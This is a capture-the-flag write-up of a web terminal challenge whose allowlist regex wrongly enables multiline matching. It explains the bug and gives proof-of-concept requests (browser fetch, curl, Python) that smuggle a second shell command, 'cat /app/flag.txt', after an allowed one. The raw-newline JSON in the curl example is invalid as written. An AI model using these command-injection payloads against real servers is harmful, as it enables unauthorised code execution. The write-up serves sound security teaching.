# CTF write‑up — **ARIKA web terminal** (allowlist regex bug → remote command execution)

---

# 1. Summary

The challenge exposes a web “terminal” that accepts commands from a browser and executes them server‑side. The server attempted to restrict allowed commands with an allowlist, but the implementation incorrectly used `re.match` with the `flags` argument set to `len(ALLOWLIST)`. This caused the `re.MULTILINE` flag to be active and allowed an attacker to put an allowed command on the first line and arbitrary shell commands on subsequent lines. Because the backend executed the full string with `sh -c`, the second line(s) ran on the server — resulting in remote code execution (RCE). The flag was located at `/app/flag.txt` (from the provided Dockerfile).

---

# 2. Recon / Observations

* Frontend: a terminal UI that POSTs JSON `{ "command": "<string>" }` to `/`.
* Backend (simplified relevant parts):

  ```py
  ALLOWLIST = ["leaks", "news", "contact", "help", "whoami", "date", "hostname", "clear"]

  if not any([ re.match(r"^%s$" % allowed, command, len(ALLOWLIST)) for allowed in ALLOWLIST]):
      return jsonify(ok=False, stderr="error: Run 'help' to see valid commands.\n", code=2)

  proc = subprocess.run(["/bin/sh", "-c", cmd], capture_output=True, text=True)
  ```
* Dockerfile revealed `COPY flag.txt /app/` and `chmod 400 /app/flag.txt` before running as `guest`, so flag is readable by the running process at `/app/flag.txt`.

---

# 3. Root cause / Vulnerability

* Misuse of `re.match`:

  * `re.match(pattern, string, flags)` expects `flags` to be a bitmask of `re` flags (e.g., `re.MULTILINE`), but the code passed `len(ALLOWLIST)` (an integer `8`) which coincidentally sets `re.MULTILINE`.
  * With `re.MULTILINE`, `^` and `$` match start/end of each line. So a payload:

    ```
    leaks
    cat /app/flag.txt
    ```

    matches `^leaks$` because the first line is `leaks`, so the allowlist check passes.
* The entire string (including the newline and the injected command) is passed to `sh -c` and executed. Newline acts as a command separator in the shell → injected command runs.

Impact: Remote command execution as the Flask process user.

---

# 4. Exploitation / Proof of Concept

> Use these from the **browser DevTools Console** while on the challenge page (same origin). They require no external tools.

## DevTools (simple fetch)

```js
fetch("/", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ command: "leaks\ncat /app/flag.txt" })
})
.then(r => r.json())
.then(j => { console.log("stdout:\n", j.stdout); console.log("stderr:\n", j.stderr); })
.catch(console.error);
```

## DevTools — use the page's editable prompt (if present)

```js
const edit = document.querySelector(".prompt-editable");
if (edit) {
  edit.textContent = "leaks\ncat /app/flag.txt";
  edit.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true }));
}
```

## Alternative PoCs (curl / Python)

If you run from another machine (not needed for the CTF but provided for completeness):

### curl (when you can preserve real newline in body)

Create `payload.json` containing:

```json
{"command":"leaks
cat /app/flag.txt"}
```

Then:

```bash
curl -s -X POST http://TARGET:5000/ -H "Content-Type: application/json" --data-binary @payload.json
```

### Python requests

```python
import requests
r = requests.post("http://TARGET:5000/", json={"command": "leaks\ncat /app/flag.txt"})
print(r.json())
```

---

# 5. Results / Example response

A successful response is JSON like:

```json
{
  "ok": true,
  "stdout": "flag{example_flag_here}\n",
  "stderr": "",
  "code": 0
}
```

(Your specific flag will appear in `stdout`.)